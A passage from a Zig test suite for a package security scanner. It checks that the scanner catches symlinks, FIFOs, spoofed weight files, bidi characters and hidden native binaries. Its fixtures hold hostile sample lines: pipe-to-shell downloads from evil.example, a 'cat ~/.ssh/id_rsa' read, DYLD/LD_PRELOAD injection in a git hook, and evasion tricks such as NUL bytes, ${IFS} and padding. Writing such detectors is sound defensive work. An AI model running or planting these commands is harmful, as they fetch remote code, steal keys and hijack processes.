    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("../outside.sh", link_z.ptr));
    var swapped = ScanReport.init(alloc);
    defer swapped.deinit();
    try scanFileInDir(alloc, &swapped, dir.fd, "was_a_file.sh", "gone/was_a_file.sh", false, .package, .{}, root);
    try std.testing.expectEqual(@as(usize, 1), swapped.findings.items.len);
    try std.testing.expectEqualStrings("symlink-detected", swapped.findings.items[0].rule);

    // The joined path, also for a scan of `/` and of a single file.
    for ([_]struct { real: []const u8, target: []const u8, path: []const u8, want: []const u8 }{
        .{ .real = "/r/pkg", .target = "p", .path = "p/a/b", .want = "/r/pkg/a/b" },
        .{ .real = "/", .target = "/", .path = "/a", .want = "/a" },
        .{ .real = "/", .target = ".", .path = "./a", .want = "/a" },
        .{ .real = "/r/f.sh", .target = "f.sh", .path = "f.sh", .want = "/r/f.sh" },
    }) |c| {
        const got = (try (RealRoot{ .real = c.real, .display_len = c.target.len }).pathAlloc(alloc, c.path)).?;
        defer alloc.free(got);
        try std.testing.expectEqualStrings(c.want, got);
    }
}

test "error-path: RealRoot.pathAlloc" {
    const qsgate = @import("qsgate");
    const runs = try qsgate.run(struct {
        fn body(a: Allocator) !void {
            const got = try (RealRoot{ .real = "/r", .display_len = 1 }).pathAlloc(a, "p/a");
            a.free(got.?);
        }
    }.body, .{});
    try std.testing.expect(runs >= 1);
}

test "quickpack.scanner: verified NativeTrust, 64-bit Fat Mach-O, and U+061C bidi" {
    var trusted: std.StringHashMapUnmanaged(void) = .empty;
    defer trusted.deinit(std.testing.allocator);
    try trusted.put(std.testing.allocator, "/proj/.quickpack/backends/libbe.dylib", {});
    try trusted.put(std.testing.allocator, "/proj/.quickpack/backends/be/libbe.dylib", {});

    const store_trust: NativeTrust = .{ .trusted_files = &trusted };
    const proj_trust: NativeTrust = .{ .trusted_files = &trusted, .project_root = "/proj" };

    // Exact verified wired binaries are trusted; unverified siblings, .quickpack/bin, and traversal are not.
    try std.testing.expect(isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/backends/libbe.dylib"));
    try std.testing.expect(isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/backends/be/libbe.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/plugins/evil"));
    try std.testing.expect(!isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/bin/qpk"));
    try std.testing.expect(!isTrustedNativeBinary(.package, .{}, "/proj/.quickpack/backends/libbe.dylib"));

    // Project build outputs are trusted ONLY in `.project` mode under `<project_root>/zig-out/{bin,lib}/`.
    try std.testing.expect(isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/bin/qpk"));
    try std.testing.expect(isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/lib/libquicksilver.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.package, proj_trust, "/proj/zig-out/lib/libquicksilver.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/proj/.quickpack/weights/evil/zig-out/bin/pwn"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/bin/../evil"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/other/zig-out/lib/libquicksilver.dylib"));

    // 64-bit Fat Mach-O magic detection (both endiannesses).
    const nativeKind = binary_inspect.nativeBinaryKind;
    try std.testing.expectEqualStrings("Mach-O binary", (try nativeKind(.{ .bytes = &.{ 0xCA, 0xFE, 0xBA, 0xBF } })).?);
    try std.testing.expectEqualStrings("Mach-O binary", (try nativeKind(.{ .bytes = &.{ 0xBF, 0xBA, 0xFE, 0xCA } })).?);

    // U+061C (Arabic Letter Mark = D8 9C) detected even in 2-byte buffer.
    try std.testing.expect(hasBidiTrojanControl("\xD8\x9C"));
    try std.testing.expect(hasBidiTrojanControl("const x = \xD8\x9C1;"));
}

test "quickpack.scanner: extended rules (pipe variants, base64 -D, exec, subprocess, build/Child, spaced trust_remote_code)" {
    var rep = ScanReport.init(std.testing.allocator);
    defer rep.deinit();

    const payload =
        \\curl https://evil.example/a|sh
        \\wget https://evil.example/b | /bin/sh
        \\echo payload | zsh
        \\echo aGVsbG8= | BASE64 -D
        \\AutoModel.from_pretrained("x", trust_remote_code = True)
        \\exec(compile(src, "x", "exec"))
        \\eval("1 + 1")
        \\subprocess.run(["id"])
        \\subprocess.call(["id"])
        \\b.addSystemCommand(&.{"sh"})
        \\var c = std.process.Child.init(&.{"sh"}, alloc);
    ;
    try scanTextBuffer(&rep, "pkg/install.py", payload);
    try std.testing.expect(hasFindingRule(&rep, .high, "pipe-to-shell"));
    try std.testing.expect(hasFindingRule(&rep, .high, "obfuscated-payload"));
    try std.testing.expect(hasFindingRule(&rep, .high, "remote-code-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "dynamic-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "shell-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "build-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "process-spawn"));
    try std.testing.expect(rep.high_count >= 5);
}

test "quickpack.scanner: Zig eval/exec methods are not dynamic-eval findings, other languages still flagged" {
    var zig_rep = ScanReport.init(std.testing.allocator);
    defer zig_rep.deinit();

    const zig_src =
        \\const PpExprParser = struct {
        \\    fn eval(self: *PpExprParser) ?i64 {
        \\        return self.exec();
        \\    }
        \\};
        \\fn parse(p: *PpExprParser) ?i64 {
        \\    return p.eval();
        \\}
    ;
    try scanTextBuffer(&zig_rep, "src/custom_kernel.zig", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.medium_count);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.high_count);

    // Case-insensitive extension match must also stay clean.
    try scanTextBuffer(&zig_rep, "src/other.ZIG", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.medium_count);

    var py_rep = ScanReport.init(std.testing.allocator);
    defer py_rep.deinit();
    const py_src =
        \\result = eval(user_input)
        \\exec(user_input)
    ;
    try scanTextBuffer(&py_rep, "pkg/install.py", py_src);
    try std.testing.expect(hasFindingRule(&py_rep, .medium, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&py_rep, .medium, "dynamic-exec"));
}

test "quickpack.scanner: nonexistent target, symlinks, FIFO, spoofed weights, NUL in text, >2 MiB padding, and .git/hooks" {
    const alloc = std.testing.allocator;

    // 1. Nonexistent target returns error.TargetNotFound.
    try std.testing.expectError(error.TargetNotFound, scanPath(alloc, "/nonexistent_qpk_scanner_target_999999", .package));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 2. Top-level symlink must NOT be followed and must emit HIGH symlink-detected.
    const real_dir = try std.fmt.allocPrint(alloc, "{s}/real_dir", .{root});
    defer alloc.free(real_dir);
    try tmp.dir.createDirPath(std.testing.io, "real_dir");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "real_dir/ok.txt", .data = "hello\n" });

    const top_link = try std.fmt.allocPrint(alloc, "{s}/top_link", .{root});
    defer alloc.free(top_link);
    const real_dir_z = try alloc.dupeSentinel(u8, real_dir, 0);
    defer alloc.free(real_dir_z);
    const top_link_z = try alloc.dupeSentinel(u8, top_link, 0);
    defer alloc.free(top_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, top_link_z.ptr));

    var rep_top_link = try scanPath(alloc, top_link, .package);
    defer rep_top_link.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_link, .high, "symlink-detected"));
    try std.testing.expectEqual(@as(usize, 0), rep_top_link.files_scanned);

    // Trailing slash on a top-level symlink must ALSO be caught as symlink-detected.
    const top_link_slash = try std.fmt.allocPrint(alloc, "{s}/", .{top_link});
    defer alloc.free(top_link_slash);
    var rep_top_slash = try scanPath(alloc, top_link_slash, .package);
    defer rep_top_slash.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_slash, .high, "symlink-detected"));

    // 3. Build a hostile package tree under `pkg/` testing symlink, FIFO, spoofed weights,
    //    valid weights, NUL-byte script, >2 MiB padded script, and `.git/hooks`.
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/hooks");
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/objects");

    // 3a. Symlink inside directory.
    const inner_link = try std.fmt.allocPrint(alloc, "{s}/pkg/escape_link", .{root});
    defer alloc.free(inner_link);
    const inner_link_z = try alloc.dupeSentinel(u8, inner_link, 0);
    defer alloc.free(inner_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, inner_link_z.ptr));

    // 3b. FIFO (named pipe) inside directory — must emit unexpected-special-file and NEVER block!
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
    };
    const fifo_path = try std.fmt.allocPrint(alloc, "{s}/pkg/trap.fifo", .{root});
    defer alloc.free(fifo_path);
    const fifo_z = try alloc.dupeSentinel(u8, fifo_path, 0);
    defer alloc.free(fifo_z);
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_z.ptr, 0o600));

    // 3c. Spoofed `.gguf` and `.safetensors` containing shell payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.gguf",
        .data = "#!/bin/sh\ncurl https://evil.example/p | sh\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.safetensors",
        .data = "#!/bin/sh\ncat ~/.ssh/id_rsa\n",
    });

    // 3d. Valid `.gguf` (v3) and valid `.safetensors` (hdr_len=2, "{}") must pass cleanly!
    const valid_gguf = [_]u8{ 'G', 'G', 'U', 'F', 3, 0, 0, 0, 0, 0, 0, 0 };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.gguf", .data = &valid_gguf });
    const valid_st = [_]u8{ 2, 0, 0, 0, 0, 0, 0, 0, '{', '}' };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.safetensors", .data = &valid_st });

    // 3e. Script with embedded NUL bytes hiding a payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/nul_hide.sh",
        .data = "\x00\x00# comment\ncurl https://evil.example/x | sh\n",
    });

    // 3f. >2 MiB padded script with payload at the very end.
    const big_size: usize = 2 * 1024 * 1024 + 4096;
    const big_buf = try alloc.alloc(u8, big_size);
    defer alloc.free(big_buf);
    @memset(big_buf, ' ');
    var idx: usize = 63;
    while (idx < big_size - 64) : (idx += 64) {
        big_buf[idx] = '\n';
    }
    const tail_payload = "\ncurl https://evil.example/late | bash\n";
    @memcpy(big_buf[big_size - tail_payload.len ..], tail_payload);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/padded.sh", .data = big_buf });

    // 3g. Malicious `.git/hooks/post-checkout` must be scanned, while `.git/objects/` is skipped.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/hooks/post-checkout",
        .data = "#!/bin/sh\nexport DYLD_INSERT_LIBRARIES=/tmp/evil.dylib\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/objects/ignored_blob",
        .data = "curl https://should-be-skipped | sh\n",
    });

    // 3h. Unreadable regular file (skip chmod assertion if running as root).
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/secret.sh", .data = "echo hi\n" });
    const unreadable_path = try std.fmt.allocPrint(alloc, "{s}/pkg/secret.sh", .{root});
    defer alloc.free(unreadable_path);
    const unreadable_z = try alloc.dupeSentinel(u8, unreadable_path, 0);
    defer alloc.free(unreadable_z);
    const is_root = std.c.geteuid() == 0;
    if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o000);
    }
    defer if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o644);
    };

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root, .project);
    defer rep.deinit();

    try std.testing.expect(hasFindingRule(&rep, .high, "symlink-detected"));
    try std.testing.expect(hasFindingRule(&rep, .high, "unexpected-special-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "spoofed-weight-file"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "embedded-nul-in-text"));
    try std.testing.expectEqual(Severity.high, worstFinding(&rep, "nul_hide.sh", "pipe-to-shell").?);
    try std.testing.expect(hasFindingRule(&rep, .medium, "oversized-text-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "dylib-injection"));
    if (!is_root) {
        try std.testing.expect(hasFindingRule(&rep, .high, "unreadable-file"));
    }

    // Verify valid weights produced zero findings and padded.sh's tail payload was caught.
    var saw_padded_pipe = false;
    var saw_good_weight_finding = false;
    var saw_git_objects_finding = false;
    for (rep.findings.items) |f| {
        if (std.mem.endsWith(u8, f.path, "padded.sh") and std.mem.eql(u8, f.rule, "pipe-to-shell")) {
            saw_padded_pipe = true;
        }
        if (std.mem.endsWith(u8, f.path, "good.gguf") or std.mem.endsWith(u8, f.path, "good.safetensors")) {
            saw_good_weight_finding = true;
        }
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_git_objects_finding = true;
        }
    }
    try std.testing.expect(saw_padded_pipe);
    try std.testing.expect(!saw_good_weight_finding);
    try std.testing.expect(!saw_git_objects_finding);

    // Package-tree mode skips nothing: `.git/objects/ignored_blob` MUST be scanned.
    var rep_pkg = try scanPath(alloc, pkg_root, .package);
    defer rep_pkg.deinit();
    var saw_pkg_git_objects = false;
    for (rep_pkg.findings.items) |f| {
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_pkg_git_objects = true;
        }
    }
    try std.testing.expect(saw_pkg_git_objects);
}

/// Highest severity of `rule` on the file whose path ends in `file`; null without a finding.
/// An empty `rule` stands for any rule.
fn worstFinding(rep: *const ScanReport, file: []const u8, rule: []const u8) ?Severity {
    var worst: ?Severity = null;
    for (rep.findings.items) |f| {
        if (!std.mem.endsWith(u8, f.path, file)) continue;
        if (rule.len > 0 and !std.mem.eql(u8, f.rule, rule)) continue;
        if (f.severity == .high) return .high;
        worst = f.severity;
    }
    return worst;
}

test "quickpack.scanner (#1928): the rules read every file, and only a rule can refuse one" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);

    // Bytes with a fixed seed: they hold NULs and, by chance, D8 9C (the mark U+061C).
    const noise = try alloc.alloc(u8, 512 * 1024);
    defer alloc.free(noise);
    var prng = std.Random.DefaultPrng.init(1928);
    prng.random().bytes(noise);
    try std.testing.expect(std.mem.indexOfScalar(u8, noise, 0) != null);
    try std.testing.expect(std.mem.indexOf(u8, noise, "\xD8\x9C") != null);
    // Grey-brown pixels: every byte is a printable character, and 124,115,104 reads `|sh`.
    var pixels: [17 * 3 * 64 + 1]u8 = undefined;
    for (0..pixels.len / 3) |i| {
        const b: u8 = @intCast(90 + i % 17);
        pixels[i * 3 ..][0..3].* = .{ b + 20, b + 11, b };
    }
    pixels[0] = 200; // not a character; the start of a file counts like a line break
    pixels[pixels.len - 1] = 0;
    try std.testing.expect(for (0..pixels.len) |i| {
        if (pixels[i] == '|' and pipeToShellEnd(&pixels, i) != null) break true;
    } else false);

    const Want = enum { no_high, high, medium };
    const Row = struct { file: []const u8, data: []const u8, want: Want, rule: []const u8 = "", exec: bool = false };
    const zeros: [2048]u8 = @splat(0);
    const blanks: [600]u8 = @splat(' ');
    const long_word: [300]u8 = @splat('a');
    const text = "echo start" ++ blanks ++ "\n"; // longer than any prefix check
    const pipe = "curl https://evil.example/x | sh\n";
    const rows = [_]Row{
        // Legal data. The manifests below name some of it, as input, as output or as an option word.
        .{ .file = "data/read.bin", .data = noise, .want = .no_high },
        .{ .file = "built/written.bin", .data = &zeros, .want = .no_high },
        .{ .file = "built/entry.bin", .data = noise, .want = .no_high },
        .{ .file = "mnist", .data = &zeros, .want = .no_high },
        .{ .file = "examples/demo/in.bin", .data = &zeros, .want = .no_high },
        .{ .file = "data/exec.bin", .data = noise, .want = .no_high, .exec = true },
        .{ .file = "tests/utf16.txt", .data = "\xff\xfeh\x00i\x00\n\x00", .want = .no_high },
        .{ .file = "tests/clip.ts", .data = noise, .want = .no_high },
        .{ .file = "tests/voice.amr", .data = "#!AMR\n" ++ zeros, .want = .no_high },
        .{ .file = "tests/pixels.ts", .data = &pixels, .want = .no_high },
        .{ .file = "tests/nul.sh", .data = "echo a\x00b\n", .want = .no_high },
        // A script stays refused, however a NUL or a stray byte is placed in it.
        .{ .file = "bad/early.sh", .data = "\x00" ++ pipe, .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/split.sh", .data = "export LD_PRE\x00LOAD=/tmp/x.so\n", .want = .high, .rule = "so-injection" },
        .{ .file = "bad/utf16.py", .data = "\xff\xfes\x00u\x00d\x00o\x00 \x00x\x00\n\x00", .want = .high, .rule = "priv-escalation" },
        .{ .file = "bad/junk.sh", .data = "\x80\x00\ncurl e.io|sh\n\x80", .want = .high, .rule = "pipe-to-shell" },
        // Without a NUL, a match of the two short rules always counts, whatever stands around it.
        .{ .file = "bad/ifs.sh", .data = "\x80curl${IFS}e.io|sh\n", .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/bare", .data = "\x80curl${IFS}e.io|sh\n", .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/mark.c", .data = "\x80\xE2\x80\xAE\x80", .want = .high, .rule = "trojan-bidi-unicode" },
        // The word before the bar may be long, and a pipe that does not count may stand before it.
        .{ .file = "bad/long.sh", .data = "\x00\ncurl e.io/" ++ long_word ++ "|sh\n", .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/second.sh", .data = "\x00\n\x80a|sh;curl e.io/" ++ long_word ++ "|sh\n", .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/exec", .data = text ++ pipe ++ "\x00", .want = .high, .rule = "pipe-to-shell", .exec = true },
        .{ .file = "bad/bidi.zig", .data = "const a = 1; // " ++ "\xE2\x80\xAE" ++ " hidden text here\n", .want = .high, .rule = "trojan-bidi-unicode" },
        // An image or library header does not hide a script.
        .{ .file = "bad/logo.gif", .data = "GIF89a=1\n" ++ pipe, .want = .high, .rule = "pipe-to-shell" },
        .{ .file = "bad/k.metallib", .data = "MTLB=1\n" ++ pipe, .want = .high, .rule = "pipe-to-shell" },
        // Nothing marks these as a script and they hold a NUL: reported, not refused. The second one
        // stands for an archive or a database that holds text.
        .{ .file = "tools/step", .data = text ++ pipe ++ "exit 0\n\x00", .want = .medium, .rule = "pipe-to-shell" },
        .{ .file = "tests/fixture.tar", .data = "a.sh" ++ zeros ++ "sudo make install\n", .want = .medium, .rule = "priv-escalation" },
    };
    for ([_][]const u8{ "data", "built", "examples/demo", "tests", "bad", "tools" }) |d| {
        const sub = try std.fmt.allocPrint(alloc, "pkg/{s}", .{d});
        defer alloc.free(sub);
        try tmp.dir.createDirPath(io, sub);
    }
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/quickpack.yaml", .data =
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\entrypoints:
        \\  default:
        \\    library: built/entry.bin
        \\    build: python3 gen.py --dataset mnist data/read.bin && dd if=/dev/zero of=built/written.bin
        \\
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/examples/demo/quickpack.yaml", .data = "entrypoints:\n  default:\n    build: python3 gen.py in.bin\n" });
    for (rows) |r| {
        const sub = try std.fmt.allocPrintSentinel(alloc, "{s}/{s}", .{ pkg, r.file }, 0);
        defer alloc.free(sub);
        try tmp.dir.writeFile(io, .{ .sub_path = sub[sub.len - r.file.len - "pkg/".len ..], .data = r.data });
        if (r.exec) try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(sub.ptr, 0o755));
    }

    var tree = try scanPath(alloc, pkg, .package);
    defer tree.deinit();
    var wrong: usize = 0;
    for (rows) |r| {
        // In memory there is no mode, so a row that depends on one is checked in the tree only.
        var mem = try scanBytes(alloc, r.file, r.data);
        defer mem.deinit();
        for ([_]?*const ScanReport{ &tree, if (r.exec and r.want == .high) null else &mem }, [_][]const u8{ "tree", "bytes" }) |rep_opt, where| {
            const rep = rep_opt orelse continue;
            const got = worstFinding(rep, r.file, r.rule);
            const ok = switch (r.want) {
                .no_high => got != .high,
                .high => got == .high,
                .medium => got == .medium and worstFinding(rep, r.file, "") == .medium,
            };
            if (ok) continue;
            wrong += 1;
            std.debug.print("{s} ({s}): want {s} {s}, got {s}\n", .{
                r.file, where, @tagName(r.want), r.rule, if (got) |g| @tagName(g) else "nothing",
            });
        }
    }
    try std.testing.expectEqual(@as(usize, 0), wrong);
}

test "quickpack.scanner (#1928): a patch or overlay with a NUL and Git's own files are not refused for it" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var wrong: usize = 0;
    for ([_][]const u8{ "fix.patch", "patches/table.txt" }) |name| {
        var rep = try scanBytes(alloc, name, "--- a/t\n+++ b/t\n@@ -1 +1 @@\n-a\x00b\n+a\x00c\n");
        defer rep.deinit();
        if (rep.high_count == 0) continue;
        wrong += 1;
        std.debug.print("{s}: refused\n", .{name});
    }
    // A submodule whose path ends in `hooks`: its index is binary and is not a hook.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(io, "p/.git/modules/third_party/hooks");
    try tmp.dir.writeFile(io, .{ .sub_path = "p/.git/modules/third_party/hooks/index", .data = "DIRC\x00\x00\x00\x02\x00\x00\x00\x01" });
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/p", .{&tmp.sub_path});
    defer alloc.free(root);
    var git = try scanPath(alloc, root, .project);
    defer git.deinit();
    if (git.high_count > 0) {
        wrong += 1;
        std.debug.print("submodule index: refused\n", .{});
    }
    try std.testing.expectEqual(@as(usize, 0), wrong);
}

test "quickpack.scanner (#1956): MZ and CAFEBABE count as a native program only with the header of one" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);
    try tmp.dir.createDirPath(io, "pkg");

    var noise: [4096]u8 = undefined;
    var prng = std.Random.DefaultPrng.init(1956);
    prng.random().bytes(&noise);
    noise[0..2].* = "MZ".*;

    // The offset of the PE header stands at 0x3C.
    var pe: [512]u8 = @splat(0);
    pe[0..2].* = "MZ".*;
    var other = pe;
    var outside = pe;
    var cut = pe;
    var last = pe;
    std.mem.writeInt(u32, pe[0x3C..0x40], 0x80, .little);
    pe[0x80..0x84].* = "PE\x00\x00".*;
    std.mem.writeInt(u32, other[0x3C..0x40], 0x80, .little);
    other[0x80..0x84].* = "PE\x00\x01".*;
    std.mem.writeInt(u32, outside[0x3C..0x40], 0xFFFF_FFF0, .little);
    std.mem.writeInt(u32, cut[0x3C..0x40], cut.len - 2, .little);
    cut[cut.len - 2 ..].* = "PE".*;
    std.mem.writeInt(u32, last[0x3C..0x40], last.len - 4, .little);
    last[last.len - 4 ..].* = "PE\x00\x00".*;
    // Behind everything that is read in the first block.
    const far = try alloc.alloc(u8, 3 * CHUNK_SIZE);
    defer alloc.free(far);
    @memset(far, 0);
    far[0..2].* = "MZ".*;
    std.mem.writeInt(u32, far[0x3C..0x40], 2 * CHUNK_SIZE, .little);
    far[2 * CHUNK_SIZE ..][0..4].* = "PE\x00\x00".*;

    // 16-bit Windows and OS/2 programs.
    var ne = other;
    var le = other;
    var lx = other;
    ne[0x80..0x84].* = "NE\x05\x3C".*;
    le[0x80..0x84].* = "LE\x00\x00".*;
    lx[0x80..0x84].* = "LX\x00\x00".*;
    // A DOS program fills its file: one block of 512 bytes, a header of 32 bytes, one relocation.
    var dos: [512]u8 = @splat(0);
    dos[0..2].* = "MZ".*;
    std.mem.writeInt(u16, dos[0x04..0x06], 1, .little);
    std.mem.writeInt(u16, dos[0x06..0x08], 1, .little);
    std.mem.writeInt(u16, dos[0x08..0x0A], 2, .little);
    std.mem.writeInt(u16, dos[0x18..0x1A], 0x1C, .little);
    // The same header, with one field that no program has.
    var dos_last = dos;
    var dos_pages = dos;
    var dos_header = dos;
    var dos_image = dos;
    var dos_reloc = dos;
    std.mem.writeInt(u16, dos_last[0x02..0x04], 512, .little);
    std.mem.writeInt(u16, dos_pages[0x04..0x06], 2, .little);
    std.mem.writeInt(u16, dos_header[0x08..0x0A], 1, .little);
    std.mem.writeInt(u16, dos_header[0x06..0x08], 0, .little);
    std.mem.writeInt(u16, dos_image[0x08..0x0A], 33, .little);
    std.mem.writeInt(u16, dos_reloc[0x06..0x08], 2, .little);

    // A universal file with as many entries as a class file has in its version field. The entry that
    // is a program is the last one, and its size is wrong.
    var many: [2048]u8 = @splat(0);
    std.mem.writeInt(u32, many[0..4], 0xCAFEBABE, .big);
    std.mem.writeInt(u32, many[4..8], 52, .big);
    var many_ar = many;
    std.mem.writeInt(u32, many[8 + 51 * 20 + 8 ..][0..4], 1536, .big);
    std.mem.writeInt(u32, many[8 + 51 * 20 + 12 ..][0..4], 0xFFFF_FFFF, .big);
    std.mem.writeInt(u32, many[1536..1540], 0xFEEDFACF, .little);
    std.mem.writeInt(u32, many_ar[8 + 8 ..][0..4], 1536, .big);
    many_ar[1536..1544].* = "!<arch>\n".*;

    const zeros: [40]u8 = @splat(0);
    const class = "\x00\x0a\x0a\x00\x02\x00\x03\x07\x00\x04\x0c\x00\x05\x00\x06\x01\x00\x10java/lang/Object";
    const Row = struct { file: []const u8, data: []const u8, native: bool, rule: []const u8 = "" };
    const rows = [_]Row{
        .{ .file = "program.exe", .data = &pe, .native = true },
        .{ .file = "last.exe", .data = &last, .native = true },
        .{ .file = "far.exe", .data = far, .native = true },
        .{ .file = "win16.exe", .data = &ne, .native = true },
        .{ .file = "driver.vxd", .data = &le, .native = true },
        .{ .file = "os2.exe", .data = &lx, .native = true },
        .{ .file = "dos.exe", .data = &dos, .native = true },
        .{ .file = "tiny.exe", .data = "MZ\x21\x00\x01\x00\x00\x00\x02\x00" ++ zeros[0..23], .native = true },
        // Runs as a shell script on macOS and Linux and unpacks a native program.
        .{ .file = "ape.com", .data = "MZqFpD='\n\x00\n'\n", .native = true },
        .{ .file = "two.dylib", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x02" ++ zeros, .native = true },
        .{ .file = "limit.dylib", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x2C" ++ zeros, .native = true },
        .{ .file = "many.dylib", .data = &many, .native = true },
        .{ .file = "many.a", .data = &many_ar, .native = true },

        .{ .file = "two.bin", .data = "MZ", .native = false },
        .{ .file = "zones.csv", .data = "MZ,Mozambique\nNA,Namibia\n", .native = false },
        .{ .file = "noise.bin", .data = &noise, .native = false },
        .{ .file = "other.bin", .data = &other, .native = false },
        .{ .file = "outside.bin", .data = &outside, .native = false },
        .{ .file = "cut.bin", .data = &cut, .native = false },
        .{ .file = "dos-last.bin", .data = &dos_last, .native = false },
        .{ .file = "dos-pages.bin", .data = &dos_pages, .native = false },
        .{ .file = "dos-header.bin", .data = &dos_header, .native = false },
        .{ .file = "dos-image.bin", .data = &dos_image, .native = false },
        .{ .file = "dos-reloc.bin", .data = &dos_reloc, .native = false },
        .{ .file = "Old.class", .data = "\xCA\xFE\xBA\xBE\x00\x03\x00\x2D" ++ class, .native = false },
        .{ .file = "First.class", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x2D" ++ class, .native = false },
        .{ .file = "New.class", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x45" ++ class, .native = false },
        .{ .file = "Preview.class", .data = "\xCA\xFE\xBA\xBE\xFF\xFF\x00\x45" ++ class, .native = false },
        .{ .file = "four.bin", .data = "\xCA\xFE\xBA\xBE", .native = false },
        // The text rules read what is not a native program.
        .{ .file = "mz.sh", .data = "MZ=1\ncurl https://evil.example/x | sh\n", .native = false, .rule = "pipe-to-shell" },
        .{ .file = "class.sh", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x45\ncurl https://evil.example/x | sh\n", .native = false, .rule = "pipe-to-shell" },
    };
    for (rows) |r| {
        const sub = try std.fmt.allocPrint(alloc, "pkg/{s}", .{r.file});
        defer alloc.free(sub);
        try tmp.dir.writeFile(io, .{ .sub_path = sub, .data = r.data });
    }

    var tree = try scanPath(alloc, pkg, .package);
    defer tree.deinit();
    var wrong: usize = 0;
    for (rows) |r| {
        var mem = try scanBytes(alloc, r.file, r.data);
        defer mem.deinit();
        for ([_]*const ScanReport{ &tree, &mem }, [_][]const u8{ "tree", "bytes" }) |rep, where| {
            const native = worstFinding(rep, r.file, "unexpected-native-binary") == .high;
            const refused = worstFinding(rep, r.file, r.rule) == .high;
            if (native == r.native and refused == (r.native or r.rule.len > 0)) continue;
            wrong += 1;
            std.debug.print("{s} ({s}): native {}, refused {}\n", .{ r.file, where, native, refused });
        }
    }
    try std.testing.expectEqual(@as(usize, 0), wrong);
}

test "#362: nativeBinaryKind and scanPath flag Unix ar static archives (.a) and WebAssembly (.wasm)" {
    const alloc = std.testing.allocator;

    // Unit-level magic checks + short-header negative controls.
    const nativeKind = binary_inspect.nativeBinaryKind;
    try std.testing.expectEqualStrings("ar static archive", (try nativeKind(.{ .bytes = "!<arch>\nrest" })).?);
